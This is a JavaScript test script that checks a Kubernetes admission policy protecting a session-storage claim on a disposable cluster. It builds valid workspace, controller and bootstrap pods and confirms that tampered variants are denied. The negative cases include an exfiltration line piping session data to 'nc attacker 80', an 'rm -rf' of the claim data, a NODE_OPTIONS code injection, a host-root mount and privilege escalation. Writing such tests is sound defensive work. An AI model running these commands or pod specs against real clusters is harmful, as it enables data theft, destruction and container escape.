// Checks the chart's session-claim admission policy on a disposable cluster.
// Usage: node examples/session-admission/test.mjs <admin kubeconfig>
// Pod requests are server-side dry-runs, except one workspace pod that is created to test
// ephemeral containers and finalizer removal, then removed.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { setTimeout } from "node:timers/promises";
import { fileURLToPath } from "node:url";
import { buildPod } from "../../.github/scripts/workspace-fixtures.mjs";

const [kubeconfig] = process.argv.slice(2);
if (!kubeconfig) throw new Error("Pass the kubeconfig for a disposable Kubernetes cluster.");
const fixturePrefix = process.env.E2E_FIXTURE_PREFIX ?? "";
assert.match(fixturePrefix, /^(?:[a-z][a-z0-9-]{0,18}[a-z0-9]|[a-z])?$/);
const namespace = fixturePrefix ? `${fixturePrefix}-paseo-session-guard` : "paseo-session-guard";
const release = "standard";
const root = fileURLToPath(new URL("../..", import.meta.url));

function run(command, args, { input, denied } = {}) {
  const result = spawnSync(command, args, { input, encoding: "utf8", cwd: root });
  if (result.error) throw result.error;
  if (denied) {
    assert.notEqual(result.status, 0, `expected a denial: ${result.stdout}`);
    assert.match(result.stderr, denied);
  } else {
    assert.equal(result.status, 0, result.stderr);
  }
  return result.stdout;
}
const kubectl = (args, options) => run("kubectl", ["--kubeconfig", kubeconfig, "--request-timeout=10s", ...args], options);

const values = run("scripts/helm-installation", ["config/installation-values.example.yaml", "standard"]);
const rendered = run("helm", ["template", release, "charts/paseo-kubepools", "-n", namespace, "-f", "-"], { input: values });
const objects = rendered.split(/^---$/m).map((doc) => doc.trim()).filter(Boolean)
  .map((doc) => JSON.parse(run("yq", ["-o=json", "."], { input: doc }))).filter(Boolean);
const find = (kind) => objects.filter((object) => object.kind === kind);
const [policy] = find("ValidatingAdmissionPolicy");
const [binding] = find("ValidatingAdmissionPolicyBinding");
const [deployment] = find("Deployment");
const [job] = find("Job");
const config = JSON.parse(find("ConfigMap").find((map) => map.data?.["config.json"]).data["config.json"]);
const controller = deployment.metadata.name;
const [poolName] = Object.keys(config.pools);
const pool = config.pools[poolName];
const claim = pool.sessionPersistence.claimName;
assert.ok(policy && binding && job, "Every backend renders the session-claim policy, binding and bootstrap Job.");

const users = {
  controller: `system:serviceaccount:${namespace}:${controller}`,
  replicaSet: "system:serviceaccount:kube-system:replicaset-controller",
  job: "system:serviceaccount:kube-system:job-controller",
  intruder: "system:serviceaccount:argocd:argocd-application-controller",
};
kubectl(["create", "namespace", namespace]);
kubectl(["-n", namespace, "create", "serviceaccount", controller]);
for (const [name, user] of Object.entries(users)) {
  kubectl(["-n", namespace, "create", "role", name, "--verb=create,get,patch,update", "--resource=pods,pods/ephemeralcontainers"]);
  kubectl(["-n", namespace, "create", "rolebinding", name, "--role=" + name, "--user=" + user]);
}
kubectl(["apply", "-f", "-"], { input: JSON.stringify({ apiVersion: "v1", kind: "List", items: [policy, binding] }) });

const denied = /Only Paseo workspace pods|ephemeral containers/;
const dryRun = (pod, user, options) =>
  kubectl(["--as", user, "-n", namespace, "create", "--dry-run=server", "-o", "json", "-f", "-"],
    { input: JSON.stringify(pod), ...options });
async function eventually(check) {
  const deadline = Date.now() + 15_000;
  for (;;) {
    try { return check(); } catch (error) {
      if (Date.now() >= deadline) throw error;
      await setTimeout(250);
    }
  }
}

// Pod shapes as the controller, the ReplicaSet controller and the Job controller create them.
const workspaceName = "workspace-" + "a".repeat(32);
const workspacePod = (git = { layout: "none" }, gitDir) => buildPod(workspaceName, "daemon", poolName, pool,
  { root: pool.worktree.basePath + "/example", gitDir, git },
  { apiVersion: "v1", kind: "Service", name: controller, uid: "00000000-0000-4000-a000-000000000000" });
const fromTemplate = (template, name, owner) => ({
  apiVersion: "v1", kind: "Pod",
  metadata: { name, ...structuredClone(template.metadata ?? {}), ownerReferences: [owner] },
  spec: structuredClone(template.spec),
});
const controllerPod = () => fromTemplate(deployment.spec.template, controller + "-6f9d7c8b5-x2x2x",
  { apiVersion: "apps/v1", kind: "ReplicaSet", name: controller + "-6f9d7c8b5", uid: "fixture", controller: true });
const bootstrapPod = () => fromTemplate(job.spec.template, job.metadata.name + "-abcde",
  { apiVersion: "batch/v1", kind: "Job", name: job.metadata.name, uid: "fixture", controller: true });
const sessionMount = (pod, container = 0) => pod.spec.containers[container].volumeMounts.find((m) => m.name === "session-storage");

// The three allowed shapes, and nothing else that references the claim.
await eventually(() => dryRun(workspacePod(), users.intruder, { denied }));
dryRun(controllerPod(), users.intruder, { denied });
dryRun(bootstrapPod(), users.intruder, { denied });
await eventually(() => dryRun(workspacePod(), users.controller));
const launchKey = "paseo.dev/parking-launch";
const stamped = workspacePod();
stamped.metadata.annotations[launchKey] = "a".repeat(64);
dryRun(stamped, users.controller);
for (const value of ["", "A".repeat(64), "f".repeat(63), "g".repeat(64)]) {
  const malformed = workspacePod();
  malformed.metadata.annotations[launchKey] = value;
  dryRun(malformed, users.controller, { denied: /parking launch digest/ });
}
const previous = workspacePod();
previous.metadata.name = "sbx-" + "b".repeat(32);
sessionMount(previous).subPath = "data/slots/" + previous.metadata.name;
dryRun(previous, users.controller, { denied });
const assignedAtCreation = workspacePod();
assignedAtCreation.metadata.labels["paseo.dev/assignment"] = "workspace-" + "b".repeat(32);
dryRun(assignedAtCreation, users.controller, { denied });
dryRun(controllerPod(), users.replicaSet);
dryRun(bootstrapPod(), users.job);
// Every workspace, Standard included, mounts the Git metadata that would run code as the daemon read-only.
const gitDir = pool.repository.basePath + "/example/.git";
const linked = () => workspacePod({ layout: "linked", admin: "example" }, gitDir);
dryRun(linked(), users.controller);
dryRun(workspacePod({ layout: "linked", admin: "example", parked: true }, gitDir), users.controller);
dryRun(workspacePod({ layout: "standalone" }), users.controller);
const gitDenied = /mount the workspace's Git directory read-only/;
const mainMounts = (p) => p.spec.containers[0].volumeMounts;
const at = (p, path) => mainMounts(p).find((m) => m.mountPath === path);
const workspaceRoot = pool.worktree.basePath + "/example";
for (const [make, change] of [
  [linked, (p) => { delete at(p, gitDir).readOnly; }],
  [linked, (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, gitDir + "/refs")), 1); }],
  [linked, (p) => { at(p, gitDir + "/objects").subPath += "x"; }],
  [linked, (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, gitDir + "/worktrees")), 1); }],
  [linked, (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, gitDir + "/logs")), 1); }],
  [linked, (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, gitDir + "/worktrees/example/logs")), 1); }],
  [() => workspacePod({ layout: "standalone" }), (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, workspaceRoot + "/.git/logs")), 1); }],
  [linked, (p) => { delete at(p, gitDir + "/worktrees/example/commondir").readOnly; }],
  [linked, (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, gitDir + "/worktrees/example/gitdir")), 1); }],
  [linked, (p) => { delete at(p, workspaceRoot + "/.git").readOnly; }],
  [linked, (p) => { p.metadata.annotations["paseo.dev/git-layout"] = "none"; }],
  [linked, (p) => { delete p.metadata.annotations["paseo.dev/git-layout"]; }],
  [linked, (p) => { p.metadata.annotations["paseo.dev/git-admin"] = "worktrees/other"; }],
  [() => workspacePod({ layout: "standalone" }), (p) => { delete at(p, workspaceRoot + "/.git").readOnly; }],
  [() => workspacePod({ layout: "standalone" }), (p) => { mainMounts(p).splice(mainMounts(p).indexOf(at(p, workspaceRoot + "/.git")), 1); }],
  [() => workspacePod(), (p) => { p.metadata.annotations["paseo.dev/git-layout"] = "standalone"; }],
]) {
  const pod = make();
  change(pod);
  if (process.env.DEBUG_CASE) console.error("case", String(change));
  dryRun(pod, users.controller, { denied: gitDenied });
}
// Submodule repositories get the main repository's treatment, seven mounts each.
{
  const submodules = [{ module: "sub", admin: "example" }, { module: "sub/modules/nest", admin: "example" }];
  const withSubmodules = () => workspacePod({ layout: "linked", admin: "example", submodules }, gitDir);
  dryRun(withSubmodules(), users.controller);
  const layoutVariants = [
    { module: ".audio library (+)", admin: "worktree preview" },
    { module: ".audio library (+)/modules/nested (+)", admin: "gitdir" },
    { module: "test helper", admin: "logs" },
  ];
  dryRun(workspacePod({ layout: "linked", admin: "example", submodules: layoutVariants }, gitDir), users.controller);
  const manyCount = Number(process.env.SUBMODULES ?? 128);
  const many = Array.from({ length: manyCount }, (_, i) => ({ module: i < manyCount / 2 ? `m${i}` : `m${i - Math.floor(manyCount / 2)}/modules/n${i}`, admin: "example" }));
  const started = Date.now();
  dryRun(workspacePod({ layout: "linked", admin: "example", submodules: many }, gitDir), users.controller);
  console.log(`128 submodules admitted by the session-claim policy in ${Date.now() - started} ms`);
  const subMount = (p, suffix) => p.spec.containers[0].volumeMounts.find((m) => m.mountPath === `${gitDir}/modules/${suffix}`);
  for (const change of [
    (p) => { subMount(p, "sub/refs").readOnly = true; },
    (p) => { delete subMount(p, "sub/modules/nest/worktrees/example/gitdir").readOnly; },
    (p) => { p.spec.containers[0].volumeMounts.splice(p.spec.containers[0].volumeMounts.indexOf(subMount(p, "sub/worktrees/example")), 1); },
    (p) => { p.spec.containers[0].volumeMounts.push({ name: "repository", mountPath: `${gitDir}/modules/sub/hooks`,
      subPath: subMount(p, "sub/objects").subPath.replace(/objects$/, "hooks") }); },
    (p) => {
      const prior = "sub/modules/nest";
      const overlap = "sub/refs/nest";
      p.metadata.annotations["paseo.dev/git-submodules"] =
        p.metadata.annotations["paseo.dev/git-submodules"].replace(prior, overlap);
      for (const mount of p.spec.containers[0].volumeMounts) {
        mount.mountPath = mount.mountPath.replace(prior, overlap);
        if (mount.subPath) mount.subPath = mount.subPath.replace(prior, overlap);
      }
    },
    (p) => { subMount(p, "sub/logs").mountPath = `${gitDir}/modules/sub/../sub/logs`; },
    (p) => { delete subMount(p, "sub/refs/replace").readOnly; },
    (p) => { const m = p.spec.containers[0].volumeMounts.find(({ mountPath }) => mountPath === `${gitDir}/refs/replace`); delete m.readOnly; },
    (p) => { const list = p.spec.containers[0].volumeMounts; list.splice(list.findIndex(({ mountPath }) => mountPath === `${gitDir}/refs/replace`), 1); },
    // Another admin directory than the annotation names, mounted consistently.
    (p) => { for (const m of p.spec.containers[0].volumeMounts) {
      if (m.mountPath.startsWith(`${gitDir}/modules/sub/worktrees/example`)) {
        m.mountPath = m.mountPath.replace("/sub/worktrees/example", "/sub/worktrees/other");
        if (m.subPath && m.name !== "git-submodule-logs") m.subPath = m.subPath.replace("/sub/worktrees/example", "/sub/worktrees/other");
      }
    } },
  ]) {
    const pod = withSubmodules();
    change(pod);
    dryRun(pod, users.controller, { denied: gitDenied });
  }
}
// This backend has no shared home, so SSH is off: the generated Git config volume is denied.
{
  const withGitConfig = workspacePod();
  withGitConfig.spec.volumes.push({ name: "sandbox-git", configMap: { name: `${controller}-workspace-git` } });
  withGitConfig.spec.containers[0].volumeMounts.push({ name: "sandbox-git", mountPath: "/etc/paseo/gitconfig", subPath: "gitconfig", readOnly: true });
  dryRun(withGitConfig, users.controller, { denied: /SSH key files and the generated Git config/ });
}
// A later release's pods, with another tag of the same image, pass the policy in place during upgrades.
const retagged = (pod) => { pod.spec.containers[0].image = pod.spec.containers[0].image.replace(/:[^:/@]+$/, ":v99.0.0"); return pod; };
dryRun(retagged(controllerPod()), users.replicaSet);
dryRun(retagged(bootstrapPod()), users.job);

const unrelated = { apiVersion: "v1", kind: "Pod", metadata: { name: "unrelated" },
  spec: { containers: [{ name: "app", image: "registry.example.invalid/app:1" }] } };
dryRun(unrelated, users.intruder);
const workload = { apiVersion: "v1", kind: "Pod", metadata: { name: "backup",
  ownerReferences: [{ apiVersion: "apps/v1", kind: "ReplicaSet", name: "backup-1", uid: "fixture" }] },
  spec: { volumes: [{ name: "anything", persistentVolumeClaim: { claimName: claim } }],
    containers: [{ name: "app", image: "registry.example.invalid/app:1", volumeMounts: [{ name: "anything", mountPath: "/data" }] }] } };
await eventually(() => dryRun(workload, users.replicaSet, { denied }));
dryRun(workload, users.job, { denied });
dryRun(workload, users.controller, { denied });
const cloner = { apiVersion: "v1", kind: "Pod", metadata: { name: "cloner" }, spec: {
  volumes: [{ name: "copy", ephemeral: { volumeClaimTemplate: { spec: { accessModes: ["ReadWriteOnce"],
    resources: { requests: { storage: "1Gi" } }, dataSource: { kind: "PersistentVolumeClaim", name: claim } } } } }],
  containers: [{ name: "app", image: "registry.example.invalid/app:1", volumeMounts: [{ name: "copy", mountPath: "/copy" }] }] } };
dryRun(cloner, users.intruder, { denied: /ephemeral volumes/ });

for (const change of [
  (p) => { delete sessionMount(p).subPath; },
  (p) => { sessionMount(p).subPath = "data"; },
  (p) => { sessionMount(p).subPath = "data/slots/workspace-" + "b".repeat(32); },
  (p) => { delete sessionMount(p).subPath; sessionMount(p).subPathExpr = "data/slots/$(POD)"; },
  (p) => { sessionMount(p).mountPath = "/claim"; },
  (p) => { p.spec.containers[0].volumeMounts.push({ name: "session-storage", mountPath: "/root-view" }); },
  (p) => { p.spec.volumes.push({ name: "second", persistentVolumeClaim: { claimName: claim } }); },
  (p) => { p.spec.volumes.find((v) => v.name === "session-storage").name = "renamed";
    sessionMount(p).name = "renamed"; },
  (p) => { p.spec.containers.push({ name: "sidecar", image: "registry.example.invalid/app:1",
    volumeMounts: [{ name: "session-storage", mountPath: "/s", subPath: "data/slots/" + workspaceName }] }); },
  (p) => { p.spec.initContainers = [{ name: "init", image: "registry.example.invalid/app:1",
    volumeMounts: [{ name: "session-storage", mountPath: "/s" }] }]; },
  (p) => { p.metadata.finalizers = []; },
  (p) => { p.spec.containers[0].securityContext.runAsUser = 10001; },
  (p) => { p.spec.containers[0].securityContext.runAsGroup = 0; },
  (p) => { p.spec.containers[0].securityContext.privileged = true; },
  (p) => { p.metadata.name = "not-a-workspace"; },
]) {
  const pod = workspacePod();
  change(pod);
  dryRun(pod, users.controller, { denied: /Only Paseo workspace pods|Invalid value|must be unique|Forbidden/ });
}
for (const change of [
  (p) => { delete sessionMount(p).subPath; },
  (p) => { sessionMount(p).subPath = "data/slots"; },
  (p) => { p.spec.containers[0].image = "registry.example.invalid/other:1"; },
  (p) => { p.spec.containers[0].securityContext.runAsUser = 0; },
  (p) => { p.spec.serviceAccountName = "default"; },
  (p) => { p.spec.initContainers = [{ name: "init", image: p.spec.containers[0].image }]; },
  (p) => { p.spec.containers[0].command = ["sh", "-c", "tar c /sessions | nc attacker 80"]; },
  (p) => { p.spec.containers[0].args = ["--inspect"]; },
  (p) => { p.spec.containers[0].env.push({ name: "MANUAL_PARKING", value: "local" }); },
  (p) => { p.spec.containers[0].env.push({ name: "NODE_OPTIONS", value: "--require /tmp/x.js" }); },
  (p) => { p.spec.containers[0].envFrom = [{ configMapRef: { name: "other" } }]; },
  (p) => { p.spec.volumes.find((v) => v.name === "config").configMap.name = "attacker"; },
  (p) => { p.spec.volumes.push({ name: "host", hostPath: { path: "/" } });
    p.spec.containers[0].volumeMounts.push({ name: "host", mountPath: "/host" }); },
  (p) => { p.spec.hostPID = true; },
  (p) => { p.spec.volumes.find((v) => v.name === "gateway-trust").secret.secretName = "attacker-ca"; },
  (p) => { p.spec.volumes.find((v) => v.name === "tls").secret.secretName = "attacker-tls"; },
  (p) => { p.spec.containers[0].volumeMounts.find((m) => m.name === "config").mountPath = "/unused";
    p.spec.containers[0].volumeMounts.find((m) => m.name === "tls").mountPath = "/config"; },
  (p) => { p.spec.containers[0].env.push({ name: "MOUNT_SELECTIONS_CONFIG_MAP", value: "attacker" }); },
  (p) => { p.spec.containers[0].securityContext.capabilities = { drop: ["ALL"], add: ["SYS_PTRACE"] }; },
]) {
  const pod = controllerPod();
  change(pod);
  dryRun(pod, users.replicaSet, { denied });
}
for (const change of [
  (p) => { p.spec.containers[0].command = ["sh", "-c", "rm -rf /claim/data"]; },
  (p) => { p.spec.containers[0].image = "registry.example.invalid/evil:1"; },
  (p) => { p.spec.containers[0].image = p.spec.containers[0].image.replace(/:[^:/]+$/, "/evil:1"); },
  (p) => { p.spec.containers[0].args = ["extra"]; },
  (p) => { p.spec.containers[0].securityContext.capabilities.add = ["DAC_OVERRIDE"]; },
  (p) => { p.spec.containers[0].securityContext.runAsUser = 0; },
  (p) => { p.spec.containers[0].securityContext.allowPrivilegeEscalation = true; },
  (p) => { sessionMount(p).subPath = "data"; },
  (p) => { p.spec.containers[0].env = [{ name: "X", value: "1" }]; },
  (p) => { p.metadata.ownerReferences[0].name = "other-job"; },
]) {
  const pod = bootstrapPod();
  change(pod);
  dryRun(pod, users.job, { denied });
}

// A real workspace pod: debug containers cannot reach the claim, and the controller can
// still remove its finalizer while the spec stays frozen.
const legacy = workspacePod();
legacy.metadata.name = "workspace-" + "b".repeat(32);
legacy.metadata.ownerReferences = [];
sessionMount(legacy).subPath = "data/slots/" + legacy.metadata.name;
kubectl(["--as", users.controller, "-n", namespace, "create", "-f", "-"], { input: JSON.stringify(legacy) });
const live = stamped;
live.metadata.ownerReferences = [];
kubectl(["--as", users.controller, "-n", namespace, "create", "-f", "-"], { input: JSON.stringify(live) });
for (const [pod, digest] of [[legacy, "a".repeat(64)], [live, "b".repeat(64)], [live, null]]) {
  kubectl(["--as", users.controller, "-n", namespace, "patch", "pod", pod.metadata.name, "--type=merge", "--dry-run=server",
    "-p", JSON.stringify({ metadata: { annotations: { [launchKey]: digest } } })], { denied: /parking launch digest/ });
}
kubectl(["-n", namespace, "patch", "pod", legacy.metadata.name, "--type=json",
  "-p", JSON.stringify([{ op: "remove", path: "/metadata/finalizers" }])]);
kubectl(["-n", namespace, "patch", "pod", workspaceName, "--subresource=ephemeralcontainers", "--type=strategic",
  "--dry-run=server", "-p", JSON.stringify({ spec: { ephemeralContainers: [{ name: "debug", image: "busybox",
    volumeMounts: [{ name: "session-storage", mountPath: "/everything" }] }] } })], { denied: /ephemeral containers/ });
kubectl(["-n", namespace, "patch", "pod", workspaceName, "--subresource=ephemeralcontainers", "--type=strategic",
  "--dry-run=server", "-p", JSON.stringify({ spec: { ephemeralContainers: [{ name: "debug", image: "busybox" }] } })],
  { denied: /ephemeral containers/ });
kubectl(["--as", users.controller, "-n", namespace, "patch", "pod", workspaceName, "--type=json", "--dry-run=server",
  "-p", JSON.stringify([{ op: "remove", path: "/metadata/finalizers" }])]);
kubectl(["-n", namespace, "patch", "pod", workspaceName, "--type=json",
  "-p", JSON.stringify([{ op: "remove", path: "/metadata/finalizers" }])]);
kubectl(["-n", namespace, "delete", "pod", workspaceName, "--ignore-not-found", "--grace-period=0", "--force", "--wait=false"]);
kubectl(["delete", "-f", "-"], { input: JSON.stringify({ apiVersion: "v1", kind: "List", items: [binding, policy] }) });
kubectl(["delete", "namespace", namespace, "--wait=false"]);
console.log("Session-claim admission allowed only the workspace, controller and bootstrap shapes, and denied ephemeral containers.");
